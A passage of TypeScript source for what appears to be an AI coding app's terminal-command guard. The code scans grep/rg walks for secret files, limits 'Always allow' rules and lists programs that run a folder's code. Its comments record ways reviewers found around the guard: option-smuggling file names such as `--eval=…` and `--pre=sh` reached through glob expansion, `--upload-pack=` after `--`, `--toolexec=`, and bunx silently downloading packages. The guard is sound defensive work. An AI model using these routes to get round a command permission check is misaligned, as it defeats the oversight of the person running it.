  for (const r of t.roots.length ? t.roots : [cwd]) {
    const real = realOrAbove(absOf(r, cwd, home))
    if (!real || !secretsLeftOut(real, cmd, [...w])) return false
  }
  return true
}

/** a content walk's secret scan looks at no more than this many entries, for no longer than this (more: asked) */
const WALK_SCAN_MAX = 400_000
const WALK_SCAN_MS = 2500

/** Every file with a secret's name that the walk would read under `root` (not through links: neither grep -r nor rg
 * follows them) is left out by the line's excludes: grep's `--exclude=GLOB` / `--exclude-dir=GLOB`, rg's `-g '!GLOB'`
 * / `--glob=!GLOB` (by the name or the path under the start, files and folders alike for rg). What the tool skips by
 * itself is skipped here too: rg leaves out `.git` and, in a git repository with no `.ignore`/`.rgignore` (which can
 * bring an ignored file back), what git ignores (asked from git itself, sealed) unless `-u`, `--no-ignore` or
 * `--no-ignore-vcs`; grep skips nothing. Hidden files count (`-uu` brings them back to rg). Any include (`--include`,
 * an rg glob without `!`, a file type) makes the excludes not count. The scan looks only at names and stops at the
 * first file left in; a tree too big to look through in time asks (re-review of #1345, follow-up). */
function secretsLeftOut(root: string, cmd: string, w: Word[]): boolean {
  const vals = w.slice(1).map((x) => x.value)
  const excl: string[] = []
  const exclDir: string[] = []
  /** include globs (rg -g without `!`, grep --include): only files one of them matches are read */
  const incl: string[] = []
  /** a file type, a case-folded or path include, an include of folders: what is read is not known here */
  let unknownSet = false
  let noIgnore = false
  for (let k = 0; k < vals.length; k++) {
    const v = vals[k]!
    if (cmd === 'rg') {
      const g = v.startsWith('--glob=') || v.startsWith('--iglob=') ? v.slice(v.indexOf('=') + 1) : (v === '-g' || v === '--glob' || v === '--iglob') ? vals[++k] ?? '' : v.startsWith('-g') && v.length > 2 ? v.slice(2) : null
      // (an include glob overrides rg's ignore files and the excludes before it: the walk is read whole, and only what
      // an include can match counts; re-review of #1352)
      if (g !== null && !g.startsWith('!')) { if (v.startsWith('--iglob') || /[/{}[\]\\]/.test(g)) unknownSet = true; else incl.push(g) }
      if (g && g.startsWith('!') && !v.startsWith('--iglob')) excl.push(g.slice(1).replace(/^\*\*\//, '').replace(/\/(\*\*)?$/, ''))
      if (/^(-t|--type|--type-add|--type-clear|-T|--type-not)(=|$)/.test(v) || /^-t./.test(v)) unknownSet = true
      if (/^-[a-zA-Z]*u/.test(v) || /^--(no-ignore|no-ignore-vcs|no-ignore-parent|no-ignore-dot|unrestricted|no-require-git)$/.test(v)) noIgnore = true
    } else {
      if (v.startsWith('--exclude=')) excl.push(v.slice(10))
      if (v.startsWith('--exclude-dir=')) exclDir.push(v.slice(14).replace(/\/$/, ''))
      if (v.startsWith('--include=')) { const g = v.slice(10); if (/[{}[\]\\]/.test(g)) unknownSet = true; else incl.push(g) }
      if (/^--include-dir(=|$)/.test(v) || v === '--include') unknownSet = true
    }
  }
  const globRx = (g: string) => { try { return new RegExp('^' + g.replace(/[.+^${}()|\\]/g, '\\$&').replace(/\*/g, '[^/]*').replace(/\?/g, '[^/]') + '$', 'su') } catch { return null } }
  const including = incl.length > 0 || unknownSet
  // with an include the excludes do not count (the last of them wins: `--exclude='*' --include='.e*v'`)
  // (a glob with `{`, `[` or `\\` is read here only as far as `*` and `?`: such an include can match anything, such an
  // exclude leaves nothing out for certain)
  const plainGlob = (g: string) => !/[{}[\]\\]/.test(g)
  const ex = including ? [] : excl.filter(plainGlob).map(globRx).filter((x): x is RegExp => !!x)
  const exd = including ? [] : exclDir.filter(plainGlob).map(globRx).filter((x): x is RegExp => !!x)
  const inc = incl.map(globRx)
  /** a secret file this walk reads: not left out by an exclude, and (with includes) one an include matches */
  const reads = (name: string, rel: string) => {
    if (ex.some((r) => r.test(name) || (cmd === 'rg' && r.test(rel)))) return false
    if (!including) return true
    if (unknownSet || inc.some((r) => !r)) return true
    return inc.some((r) => r!.test(name) || r!.test(rel))
  }
  const dirOut = (name: string, rel: string) => exd.some((r) => r.test(name)) || (cmd === 'rg' && (name === '.git' || ex.some((r) => r.test(name) || r.test(rel))))
  let st
  try { st = lstatSync(root) } catch { return true }
  if (!st.isDirectory()) { const name = root.split(/[\\/]/).pop() ?? ''; return !secretName(root) || !reads(name, name) }
  const deadline = Date.now() + WALK_SCAN_MS
  let left = WALK_SCAN_MAX
  /** false: a secret is read, or the tree is too big; true: none */
  const walk = (dir: string, rel: string): boolean => {
    let ents: import('node:fs').Dirent[]
    try { ents = readdirSync(dir, { withFileTypes: true }) } catch { return true }
    for (const e of ents) {
      if (--left < 0 || Date.now() > deadline) return false
      if (e.isSymbolicLink()) continue
      const r = rel ? `${rel}/${e.name}` : e.name
      if (e.isDirectory()) {
        if (dirOut(e.name, r)) continue
        if (!walk(join(dir, e.name), r)) return false
        continue
      }
      if (SECRET_NAME.test(e.name) && reads(e.name, r) && secretName(join(dir, e.name))) return false
    }
    return true
  }
  // rg in a git repository, with no include (an include reads ignored files too) and no -u/--no-ignore: what git does
  // not ignore. Not when an ignore file of rg's own (.ignore, .rgignore) is there, also one git ignores, or in a
  // folder above up to the repository's top (it can bring an ignored file back); a submodule or another repository
  // inside is walked whole (re-review of #1352)
  if (cmd === 'rg' && !noIgnore && !including) {
    const listed = gitListed(root, false)
    const ignored = listed ? gitListed(root, true) : null
    const top = gitTopOf(root)
    let rgIgnore = !listed || !ignored || !top
    if (!rgIgnore) rgIgnore = [...listed!, ...ignored!].some((p) => /(^|\/)\.(ignore|rgignore)\/?$/.test(p))
    // (rg reads them in every folder above, up to `/`)
    if (!rgIgnore) for (let d = root; ; d = dirname(d)) {
      if (exists(join(d, '.ignore')) || exists(join(d, '.rgignore'))) { rgIgnore = true; break }
      if (dirname(d) === d) break
    }
    if (!rgIgnore) {
      for (const p of listed!) {
        if (--left < 0 || Date.now() > deadline) return false
        const d = p.replace(/\/$/, '')
        const segs = d.split('/')
        if (segs.some((seg, i) => dirOut(seg, segs.slice(0, i + 1).join('/')))) continue
        const full = join(root, d)
        let ls
        try { ls = lstatSync(full) } catch { continue }
        if (ls.isSymbolicLink()) continue
        // an untracked repository (`dir/`) or a submodule (a gitlink): every name in it
        if (ls.isDirectory()) { if (!walk(full, d)) return false; continue }
        const name = segs.at(-1)!
        if (SECRET_NAME.test(name) && reads(name, d) && secretName(full)) return false
      }
      return true
    }
  }
  return walk(root, '')
}

/** the top of the git repository `dir` is in (the nearest folder above with `.git`), or null */
function gitTopOf(dir: string): string | null {
  for (let d = dir; ; d = dirname(d)) {
    if (exists(join(d, '.git'))) return d
    if (dirname(d) === d) return null
  }
}

/** What git lists under `root` (`ls-files --exclude-standard`, relative to `root`): with `ignored`, the paths it
 * ignores (a folder as `dir/`), else what it does not (tracked, and untracked not ignored; an untracked repository
 * as `dir/`). Run sealed (no global or system config, no fsmonitor, no hooks); null outside a repository or when git
 * cannot answer. */
function gitListed(root: string, ignored: boolean): string[] | null {
  const program = gitProgram(root)
  if (!program) return null
  const env = gitSealedBase(process.env)
  env.GIT_OPTIONAL_LOCKS = '0'
  env.GIT_TERMINAL_PROMPT = '0'
  const seal: (readonly [string, string])[] = [['core.fsmonitor', 'false'], ['core.pager', 'cat'], ...gitSeal()]
  seal.forEach(([k, v], i) => { env[`GIT_CONFIG_KEY_${i}`] = k; env[`GIT_CONFIG_VALUE_${i}`] = v })
  env.GIT_CONFIG_COUNT = String(seal.length)
  const args = ignored ? ['ls-files', '-z', '--others', '--ignored', '--exclude-standard', '--directory'] : ['ls-files', '-z', '--cached', '--others', '--exclude-standard']
  try {
    const r = spawnSync(program, args, { cwd: root, env, encoding: 'utf8', timeout: 5000, stdio: ['ignore', 'pipe', 'ignore'], maxBuffer: 128 * 1024 * 1024 })
    if (r.error || r.status !== 0) return null
    return r.stdout.split('\0').filter(Boolean)
  } catch { return null }
}

/** at most this many names one glob may match for its matches to be checked */
const GLOB_MAX = 2000

/** The part with each unquoted glob that is plain here read as the files it names (`glob` off): one in the last step of
 * a path only (`*.png`, `out/frame-??.jpg`, not `*` /x or `**`), whose matches now in that folder are none that starts
 * with `-` (it would be an option: `find . -de*`, `make *` with a file `--eval=…`), no link and no secret's file or
 * place. Unchanged when any glob is not. */
function plainGlobs(n: Normal, cwd: string, home: string): Normal {
  if (![...n.wrapperArgs, ...n.words.slice(1)].some((w) => w.glob)) return n
  const roots = secretRoots(home)
  const plain = (w: Word): boolean => {
    const v = w.value
    if (v.includes(VAR_OPEN) || v.includes('**')) return false
    const cut = v.lastIndexOf('/')
    const dir = cut >= 0 ? v.slice(0, cut) || '/' : ''
    const pat = v.slice(cut + 1)
    if (/[*?[]/.test(dir) || !/[*?[]/.test(pat)) return false
    // only `*` and `?` among plain name characters (no `[…]` class, no `~`, `^`, `#` of zsh's extended globs: security
    // review of this change, `[[:punct:]]*` named `--pre=sh`). Matched wider than any shell would (case folded, dot
    // names too: nocaseglob, globdots and dotglob may be on in the person's startup files), by characters (`u`)
    if (!/^[A-Za-z0-9._@%+,=*?-]+$/u.test(pat)) return false
    const re = [...pat].map((ch) => (ch === '*' ? '.*' : ch === '?' ? '.' : ch.replace(/[.+^${}()|\\]/g, '\\$&'))).join('')
    let rx: RegExp
    try { rx = new RegExp(`^${re}$`, 'isu') } catch { return false }
    const at = dir ? absOf(dir, cwd, home) : cwd
    let names: string[]
    try { names = readdirSync(at) } catch { return true /* nothing there: the shell names nothing (zsh) or passes it as written */ }
    if (names.length > GLOB_MAX) return false
    for (const name of names) {
      if (!rx.test(name)) continue
      if (name.startsWith('-') || (SECRET_NAME.test(name) && secretName(join(at, name)))) return false
      const full = join(at, name)
      try { if (lstatSync(full).isSymbolicLink()) return false } catch { return false }
      if (secretPath(full, roots)) return false
    }
    return true
  }
  const fix = (w: Word) => (w.glob ? (plain(w) ? { ...w, glob: false } : null) : w)
  const words = [n.words[0]!, ...n.words.slice(1).map(fix)]
  const wrapperArgs = n.wrapperArgs.map(fix)
  if (words.some((w) => !w) || wrapperArgs.some((w) => !w)) return n
  return { ...n, words: words as Word[], wrapperArgs: wrapperArgs as Word[] }
}

/** grep's and rg's options whose value is a name pattern, never a file they open */
const NAME_PATTERN_OPT = /^--(exclude|exclude-dir|include|include-dir|glob|iglob)=/

/** Does a part name a secret place or a secret's file (as written or by its real path)? */
function namesSecret(n: Normal, cwd: string, at: FreeReadAt): boolean {
  for (const w of n.words.slice(1)) {
    const v = w.value
    if (NAME_PATTERN_OPT.test(v)) continue
    for (const x of [v, ...(v.startsWith('--') && v.includes('=') ? [v.slice(v.indexOf('=') + 1)] : []), ...embedded(v).paths]) {
      if (!x || (x.startsWith('-') && x === v)) continue
      if (!pathLike(x, cwd) && !SECRET_NAME.test(x)) continue
      const abs = absOf(x, cwd, at.home)
      if (secretPath(abs, at.roots)) return true
      const real = realOrAbove(abs)
      if (real && secretPath(real, at.roots)) return true
    }
  }
  return false
}

/** Programs that run code a folder holds (its scripts, its build files, its settings and hooks) or open it in an app
 * that may (an editor runs a folder's settings and tasks): received team files ask once before such a line only
 * (docs/decisions/20261210-free-reads-like-claude-code.md, "received team files"). */
const FOLDER_CODE = new Set(['npm', 'pnpm', 'yarn', 'bun', 'npx', 'bunx', 'deno', 'make', 'gmake', 'just', 'rake', 'gradle', 'gradlew', 'mvn', 'mvnw', 'ant',
  'cmake', 'ninja', 'meson', 'go', 'cargo', 'rustc', 'pytest', 'jest', 'vitest', 'mocha', 'playwright', 'tox', 'nox', 'pre-commit', 'turbo', 'nx', 'lerna',
  'vite', 'next', 'nuxt', 'astro', 'remotion', 'tsc', 'tsx', 'ts-node', 'webpack', 'rollup', 'esbuild', 'parcel', 'eslint', 'prettier', 'docker', 'docker-compose',
  'podman', 'pip', 'pip3', 'pipx', 'poetry', 'pipenv', 'uv', 'uvx', 'composer', 'bundle', 'rails', 'swift', 'dotnet', 'mix', 'flutter', 'dart', 'code',
  'cursor', 'codium', 'idea', 'subl', 'open', 'xdg-open', 'start', 'direnv', 'invoke-item', 'ii', 'start-process', 'saps', 'invoke-expression', 'iex', 'xargs', 'env'])
/** git subcommands that run the repository's hooks (a hooks folder such as .husky comes with the folder's files) */
const GIT_HOOKED = new Set(['commit', 'merge', 'push', 'rebase', 'checkout', 'switch', 'pull', 'am', 'cherry-pick', 'revert', 'stash', 'worktree', 'clone', 'submodule'])

/** Does the line run code the folder holds: a runner or a build or test tool, a script by its path (`./x`, `bin/run`),
 * git that runs hooks, or an editor or `open`? A line this cannot read counts (fail closed). */
export function runsFolderCode(command: string, o: { platform: NodeJS.Platform; shell: TermShell }): boolean {
  const code = (words: string[]): boolean => {
    const c = (words[0] ?? '').replace(/^.*[\\/]/, '').toLowerCase().replace(/\.(exe|cmd|bat|ps1)$/, '')
    if (!c) return false
    if (/[\\/]/.test(words[0]!)) return true
    if (isRunner(c) || FOLDER_CODE.has(c)) return true
    // git: every subcommand but the reads (hooks such as reference-transaction and pre-auto-gc, and filters, run in
    // most others)
    if (c === 'git') { const sub = words.slice(1).find((w) => !w.startsWith('-')) ?? ''; return GIT_HOOKED.has(sub) || !GIT_FREE_READS.has(sub) || words.slice(1).some((w) => /^-c|^--exec|^--config-env/.test(w)) }
    // awk runs a program file with -f; sed a script file (GNU sed's `e` runs a shell)
    if (/^(awk|gawk|mawk|nawk)$/.test(c)) return true
    if (c === 'sed' && words.slice(1).some((w) => /^(-[a-zA-Z]*f|--file)/.test(w))) return true
    return false
  }
  if (o.platform === 'win32' && o.shell === 'powershell') {
    const st = psLine(command, { discard: true })
    if (!st) return true
    return st.some((pipe) => pipe.some((words) => code(words.map((w) => w.value))))
  }
  const toks = tokenize(command)
  const parts = toks ? partsOf(toks) : null
  if (!parts) return true
  return parts.some((p) => { const n = normalize(p); return !!n.unsafeEnv || code(n.words.map((w) => w.value)) })
}

/** Is every part of the line a read (a command of the free-read set, git with a read subcommand), whatever its paths?
 * Such a line never needs the chat's folder: it runs there when one is linked, else in the home folder, and the folder
 * question is not asked (main/terminal.ts). Windows PowerShell: its read-only cmdlets and git reads. */
export function readsOnly(command: string, o: { platform: NodeJS.Platform; shell: TermShell }): boolean {
  if (o.platform === 'win32' && o.shell === 'powershell') {
    const st = psLine(command, { discard: true })
    if (!st) return false
    return st.every((pipe) => pipe.every((words) => {
      const cmd = psCommand(words[0]!.value)
      if (cmd.kind === 'cmdlet') return ['Get-ChildItem', 'Get-Content', 'Select-String', 'Get-Location', 'Set-Location', 'Write-Output', 'Get-Item'].includes(cmd.name)
      return cmd.name === 'git' && GIT_FREE_READS.has(words.slice(1).find((x) => !x.value.startsWith('-'))?.value ?? '')
    }))
  }
  if (o.platform === 'win32' || o.shell !== 'posix') return false
  const toks = tokenize(command)
  const parts = toks ? partsOf(toks) : null
  if (!parts) return false
  return parts.every((p) => {
    const n = normalize(p)
    const c = n.words[0]
    if (!c || c.quoted || n.unsafeEnv || !FREE_READ.has(c.value) || wrapperWrites(n)) return false
    if (p.redirects.some((r) => (r.target && r.target.value !== '/dev/null') || (r.op.startsWith('<') && r.target))) return false
    if (never(n, p.piped)) return false
    // flags that write or run something (`sort -o`, `find -delete`, uniq's output file): not a read
    if (c.value !== 'git') return freeFlagsOk(c.value, n.words.slice(1)) && (NO_FILES.has(c.value) || c.value === 'cd' || readTargets(c.value, n.words) !== null)
    // git: its read subcommand after -C and the plain options
    let i = 1
    while (i < n.words.length && n.words[i]!.value.startsWith('-')) i += n.words[i]!.value === '-C' ? 2 : 1
    return GIT_FREE_READS.has(n.words[i]?.value ?? '')
  })
}

// ------------------------------------------------------------------ patterns

/** Does the pattern match the part's text (Claude Code: `*` is any text, a trailing ` *` alone also matches the bare
 * command, `:*` at the end is ` *`)? */
export function patternMatches(pattern: string, text: string): boolean {
  let p = pattern.trim()
  if (p.endsWith(':*')) p = p.slice(0, -2) + ' *'
  const stars = (p.match(/\*/g) ?? []).length
  if (stars === 0) return p === text
  const esc = (s: string) => s.replace(/[.+?^${}()|[\]\\]/g, '\\$&')
  if (stars === 1 && p.endsWith(' *')) {
    const head = p.slice(0, -2)
    return text === head || text.startsWith(head + ' ')
  }
  const re = new RegExp('^' + p.split('*').map(esc).join('[\\s\\S]*') + '$')
  return re.test(text)
}

/** a pattern this app can keep: one plain line, a sane length */
export function validPattern(p: unknown): p is string {
  return typeof p === 'string' && p.trim() === p && p.length > 0 && p.length <= 1000 && !/[\u0000-\u001f\u007f-\u009f]/.test(p) && !ODD_CHAR.test(p)
}

/** programs whose whole use may get `<program> *`. find (docs/decisions/20261206-terminal-discard-redirects.md): it
 * only lists names; what runs or writes (-exec, -delete, -fprint, ...) is never covered (FIND_ACTIONS), and its start
 * paths are checked like every path. Its exact line often holds a quoted `*` (`-name "*.ts"`), which an exact rule
 * cannot show, so it had no Always at all. */
const PROGRAM_STAR = new Set(['ffmpeg', 'ffprobe', 'magick', 'make', 'find'])
/** program + subcommand that may get `<program> <subcommand> *` (everything else: the exact part) */
const SUB_STAR: Record<string, Set<string>> = {
  // the plan's list (security review of #918: nothing more)
  npm: new Set(['run', 'test', 'start']),
  pnpm: new Set(['run']),
  yarn: new Set(['run']),
  bun: new Set(['run', 'test']),
  // (review of #918: not checkout, switch, pull or push; those get the exact line only, see gitOtherRepo)
  git: new Set(['commit', 'add']),
  cargo: new Set(['build', 'test', 'check']),
  go: new Set(['build', 'test']),
}
const PLAIN = /^[a-z][a-z0-9._:-]*$/
const PKG = /^[a-z0-9][a-z0-9._-]*$/

/** the text a part is matched as: its words as typed, one space apart, after the wrappers and safe variables */
export const textOf = (n: Normal) => n.words.map((w) => w.raw).join(' ')
/** A part's words with its redirects after them, as an exact rule of a part that reads or writes a file shows them:
 * `npm run build > out/log.txt 2>&1` (a discard to /dev/null stays out, as in the text a rule matches without one) */
function withRedirects(words: string, p: Part): string {
  const r = p.redirects.filter((x) => !(x.target && x.target.value === '/dev/null')).map((x) => `${x.fd}${x.op}${x.target ? x.target.raw : (x.dup ?? '')}`)
  return r.length ? `${words} ${r.join(' ')}` : words
}

/** The rule "Always allow" offers for one part, or null where no rule could cover it safely. */
/** Build tools and runners: a ` *` rule covers only plain words after it (targets, script names, package paths), never
 * an option. Any word starting with `-` before `--` (the words after `--` go to the script) keeps a ` *` rule from
 * matching; only an exact rule (the whole line the person saw) covers it (final pass of #918: an allowlist instead of
 * the per-flag denylists, which missed `--toolexec=`, npm's abbreviations `--scr=`, `-Zfoo`, `-ldflags=-extld=`). */
const BUILD_TOOLS = new Set(['make', 'gmake', 'go', 'cargo', 'npm', 'pnpm', 'yarn', 'bun', 'git'])
const RUNNERS_OF_SCRIPTS = new Set(['npm', 'pnpm', 'yarn', 'bun'])

/** The scripts of the folder's package.json, read now (what `npm run <name>` runs), or none. */
function packageScripts(cwd: string): Set<string> {
  try {
    const st = lstatSync(join(cwd, 'package.json'))
    if (!st.isFile() || st.size > 1_000_000) return new Set()
    const scripts = (JSON.parse(readFileSync(join(cwd, 'package.json'), 'utf8')) as { scripts?: unknown }).scripts
    return new Set(scripts && typeof scripts === 'object' ? Object.keys(scripts) : [])
  } catch {
    return new Set()
  }
}

/** Only an exact rule may cover this part (final pass of #918, the allowlist model): a build tool, runner or git with
 * an option before `--` (git commit's `-m <one word>` is the one option a ` *` rule takes), or `<pm> run <name>` where
 * `<name>` is not a script of the folder's package.json (bun and yarn would start any program of that name). */
export function onlyExact(n: Normal, cwd: string, changedBefore = false): boolean {
  const w = n.words
  if (!w.length || !BUILD_TOOLS.has(w[0]!.value)) return false
  const c = w[0]!.value
  // a subcommand that is not in the ` *` table: only the exact line, also for a ` *` rule kept before (an older build
  // offered `git pull *`)
  if (SUB_STAR[c] && !PROGRAM_STAR.has(c) && !(w[1] && !w[1].quoted && SUB_STAR[c]!.has(w[1].value))) return true
  if (RUNNERS_OF_SCRIPTS.has(c) && w[1]?.value === 'run') {
    const name = w[2]
    // (a part before it that is not read-only may change package.json first: `git checkout other && … bun run sh`)
    if (changedBefore || !name || name.quoted || !packageScripts(cwd).has(name.value)) return true
  }
  for (let i = 1; i < w.length; i++) {
    const v = w[i]!.value
    // git passes words after `--` on (git pull -- --upload-pack=…): for git an option anywhere keeps a ` *` rule off
    if (v === '--' && c !== 'git') return false
    if (v === '--') continue
    if (c === 'git' && w[1]?.value === 'commit' && v === '-m' && i + 1 < w.length && !w[i + 1]!.value.startsWith('-')) { i++; continue }
    if (v.startsWith('-')) return true
  }
  return false
}

/** `globs`: the shell expands unquoted globs (POSIX); PowerShell passes them to a program as written */
export function offerFor(n: Normal, folder: string, cwd: string = folder, changedBefore = false, globs = true): string | null {
  const w = n.words
  if (!w.length || n.unsafeEnv || w[0]!.quoted) return null
  // options of a build tool, or a run of something that is not the folder's script: only the exact line
  if (onlyExact(n, cwd, changedBefore)) {
    const exact = textOf(n)
    return exact.includes('*') ? null : exact
  }
  // an unquoted glob argument: what it runs depends on the folder's file names at that moment, so no rule is offered
  // (no ` *` rule covers it: starRuleHolds)
  if (globs && [...n.wrapperArgs, ...w.slice(1)].some((x) => x.glob)) return null
  const c = w[0]!.value
  const a = w[1]?.value
  const plain = (x: Word | undefined) => !!x && !x.quoted && PLAIN.test(x.value)
  if (PROGRAM_STAR.has(c)) {
    // make, remotion and hyperframes: a subcommand that is a plain word goes in the rule where the table says so
    if (SUB_STAR[c] && plain(w[1]) && SUB_STAR[c]!.has(a!)) return `${c} ${a} *`
    return `${c} *`
  }
  if (SUB_STAR[c] && plain(w[1]) && SUB_STAR[c]!.has(a!)) return `${c} ${a} *`
  // a package runner: only a package already in this folder, so nothing is downloaded (npx remotion render *)
  const runner = c === 'npx' || c === 'bunx' ? 1 : c === 'pnpm' && a === 'exec' ? 2 : 0
  if (runner) {
    const pkg = w[runner]
    if (pkg && !pkg.quoted && PKG.test(pkg.value) && localBin(folder, pkg.value)) {
      const sub = w[runner + 1]
      const head = w.slice(0, runner + 1).map((x) => x.raw).join(' ')
      return plain(sub) ? `${head} ${sub!.value} *` : `${head} *`
    }
  }
  // everything else, runners of code included: the exact part (never one with a `*` of its own: it would read as a
  // pattern)
  const exact = textOf(n)
  return exact.includes('*') ? null : exact
}

/** The package a package runner part runs (`npx tsc …`, `bunx tsc …`, `pnpm exec tsc …`): its name, '' when the word
 * is not a plain package name, null when the part is not a package runner. */
function runnerPkg(n: Normal): string | null {
  const w = n.words
  const c = w[0]
  if (!c || c.quoted) return null
  // runners that always fetch from the registry: never a ` *` rule (review of #1035)
  if (c.value === 'pnpx' || (['pnpm', 'yarn'].includes(c.value) && w[1]?.value === 'dlx') || (c.value === 'bun' && w[1]?.value === 'x') || (c.value === 'npm' && ['exec', 'x'].includes(w[1]?.value ?? ''))) return ''
  const at = c.value === 'npx' || c.value === 'bunx' ? 1 : c.value === 'pnpm' && w[1]?.value === 'exec' ? 2 : 0
  if (!at) return null
  const pkg = w[at]
  return pkg && !pkg.quoted && PKG.test(pkg.value) ? pkg.value : ''
}

/** May a ` *` rule cover this part in `cwd`? Not a package runner whose program is not in `cwd`'s node_modules/.bin now
 * (re-audit 12-03b P3-A: the rule was offered while it was there, but bunx downloads and runs the registry package of
 * that name when it is gone, or in a subfolder with a package.json of its own, with no prompt). */
export function starRuleHolds(n: Normal, cwd: string, globs = true): boolean {
  // an unquoted glob argument: the shell expands it to file names, which may be options (`find . -ex*` with a file
  // named `-exec`, `make build*` with one named `--eval=…`): only an exact rule covers it, as the read-only set refuses
  // it (security review of #1161)
  if (globs && [...n.wrapperArgs, ...n.words.slice(1)].some((x) => x.glob)) return false
  const pkg = runnerPkg(n)
  return pkg === null || (pkg !== '' && localBin(cwd, pkg))
}

function localBin(folder: string, pkg: string): boolean {
  const bin = join(folder, 'node_modules', '.bin', pkg)
  try {
    if (!existsSync(bin)) return false
    const real = realpathSync(bin)
    return within(real, folder) && statSync(real).isFile()
  } catch { return false }
}

// ------------------------------------------------------------------ the decision

/** Does `rule` hold for a run that starts in `folder`? Its own folder or one under it; a rule of the home folder only
 * for the home folder itself (or it would cover the whole disk). */
export function ruleHoldsIn(rule: Pick<TermRule, 'folder'>, folder: string, home: string, platform?: NodeJS.Platform): boolean {
  if (platform === 'win32') {
    // Windows: case-folded, `\` and `/` alike
    if (winWithin(home, rule.folder)) return winWithin(folder, rule.folder) && winWithin(rule.folder, folder)
    return winWithin(folder, rule.folder)
  }
  // (and of a folder above the home folder only for that folder: re-audit 2026-12-03 P3-2)
  if (homeOrAbove(rule.folder, home)) return folder === rule.folder
  return within(folder, rule.folder)
}

/** The folders a line moves to with `cd` (or `pushd`, `chdir`, PowerShell's `Set-Location`, `sl`, `Push-Location`),
 * as absolute paths from `cwd`: what the folder sync's received-code check looks at besides the start folder (review of
 * #1028 H3). Null when it cannot be told for certain (a line this does not read, a `cd` with no word, `-`, a variable, a
 * glob or more than one word): the caller then counts every synced folder. */
export function cdTargets(command: string, cwd: string, home: string): string[] | null {
  const toks = tokenize(command)
  if (!toks) return null
  const parts = partsOf(toks)
  if (!parts) return null
  const out: string[] = []
  let here = cwd
  for (const p of parts) {
    const n = normalize(p)
    const c = n.words[0]
    if (!c) continue
    if (!/^(cd|pushd|popd|chdir|set-location|sl|push-location|pop-location)$/i.test(c.value)) continue
    const args = n.words.slice(1).filter((w) => !/^-(L|P|e|@|LiteralPath|Path)$/i.test(w.value))
    if (args.length !== 1) return null
    const a = args[0]!
    if (a.glob || a.value === '-' || a.raw.includes('$') || a.raw.includes('`') || /^~[^/]/.test(a.value)) return null
    here = absOf(a.value, here, home)
    out.push(here)
  }
  return out
}

/** What happens to one command line that passed the guard (terminal-guard.ts checkCommand). */
export function decide(i: MatchInput): Decision {
  if (i.platform === 'win32' && i.shell === 'powershell') return decidePowerShell(i)
  if (i.platform === 'win32' || i.shell !== 'posix') return { kind: 'ask', offer: [], why: 'platform' }
  const toks = tokenizeAs(i.command, { vars: true, parens: true })
  if (!toks) return { kind: 'ask', offer: [], why: 'form' }
  const parts = partsOf(toks)
  if (!parts) return { kind: 'ask', offer: [], why: 'form' }
  const rules = i.rules.filter((r) => ruleHoldsIn(r, i.folder, i.home))
  /** the folder and the `cd` state before each open subshell, back at its `)` */
  const kept: { cwd: string; movedCd: boolean }[] = []
  let closing = 0
  const used: TermRule[] = []
  const offers: string[] = []
  let why: NoAlways | undefined
  let allCovered = true
  let cwd = i.folder
  let movedCd = false
  const free: FreeReadAt = { home: i.home, roots: secretRoots(i.home, i.secret ?? []), ...(i.gitRunsPrograms ? { gitRunsPrograms: i.gitRunsPrograms } : {}) }
  /** git reads the read-only set covered */
  const roGit: Normal[] = []
  /** a part before this one was not read-only (it may have changed the folder's files) */
  let changedBefore = false
  for (const p of parts) {
    // a `cd` inside a subshell holds until its `)`
    for (; closing > 0; closing--) { const k = kept.pop()!; cwd = k.cwd; movedCd = k.movedCd }
    for (let k = 0; k < (p.open ?? 0); k++) kept.push({ cwd, movedCd })
    closing = p.close ?? 0
    const n0 = normalize(p)
    if (!n0.words.length) { allCovered = false; why ??= 'form'; continue }
    const c = n0.words[0]!
    if (c.glob || c.raw.includes(VAR_OPEN)) { allCovered = false; why ??= 'form'; continue }
    // a variable (`$HOME`, `$OUT`): only an exact rule of the line as written covers the part, never a read with no
    // click or a ` *` rule (what it holds is not known here); a `cd` to one is not followed (asks audit #9)
    if (n0.words.some((w) => w.raw.includes(VAR_OPEN)) || n0.wrapperArgs.some((w) => w.raw.includes(VAR_OPEN)) || p.redirects.some((r) => r.target?.raw.includes(VAR_OPEN))) {
      changedBefore = true
      if (never(n0, p.piped, cwd)) { allCovered = false; why = 'never'; continue }
      // (nor a redirect into one: where it writes is not known)
      if (n0.unsafeEnv || /^(cd|pushd|popd|chdir)$/.test(c.value) || p.redirects.some((r) => r.target?.raw.includes(VAR_OPEN))) { allCovered = false; why ??= 'form'; continue }
      if (!within(cwd, i.folder)) { allCovered = false; why ??= 'outside'; continue }
      const text = showVars(p.redirects.some((r) => r.target && r.target.value !== '/dev/null') ? withRedirects(textOf(n0), p) : textOf(n0))
      const hit = rules.find((r) => !r.pattern.includes('*') && r.pattern === text)
      if (hit) { if (!used.includes(hit)) used.push(hit); continue }
      allCovered = false
      if (text.includes('*')) why ??= 'unshowable'
      else if (!offers.includes(text)) offers.push(text)
      continue
    }
    // an unquoted glob whose matches here are known and plain (no name that starts with `-`, no link; the folder it
    // lists is the one written): read as the files it names, so a read runs and a ` *` rule covers it (asks audit #9;
    // a glob after a part that changed files is not known: still asked)
    const n = changedBefore ? n0 : plainGlobs(n0, cwd, i.home)
    const globbed = n !== n0
    // keywords of the shell's own grammar: not read here
    if (!c.quoted && /^(if|then|else|elif|fi|for|while|until|do|done|case|esac|select|function|coproc|\[\[|\]\]|repeat|foreach|end)$/.test(c.value)) { allCovered = false; why ??= 'form'; continue }
    // a read anywhere in the home folder (docs/decisions/20261210-free-reads-like-claude-code.md): no click, in the
    // chat's folder or out of it, as Claude Code's Read, Grep, Glob and read-only Bash. After a part that is not a read
    // a read that names a path needs a rule of its own (a build may have made a link to a secret place: #1141)
    const isGitPart = c.value === 'git' && !c.quoted
    const fr = changedBefore && roTakesPath(n) ? null : freeRead(n, p, cwd, free)
    if (fr !== null) {
      if (fr) {
        if (fr !== cwd) movedCd = true
        cwd = fr
      }
      if (isGitPart) roGit.push(n)
      continue
    }
    if (never(n, p.piped, cwd)) { allCovered = false; why = 'never'; continue }
    // a line that went out of the folder with `cd`: a rule of the folder never covers what runs there
    if (!within(cwd, i.folder)) { allCovered = false; why ??= 'outside'; continue }
    // (grep, rg and diff use -C for lines of context)
    if (n.words.slice(1).some((w) => LEAVES.test(w.value) && !(/^-C/.test(w.value) && CONTEXT_C.has(c.value)))) { allCovered = false; why ??= 'outside'; continue }
    if (!pathsInside(n, p, cwd, i.folder, i.home)) { allCovered = false; why ??= 'outside'; continue }
    // a redirect to or from a file inside the folder (anything but /dev/null; outside was refused just above): never a
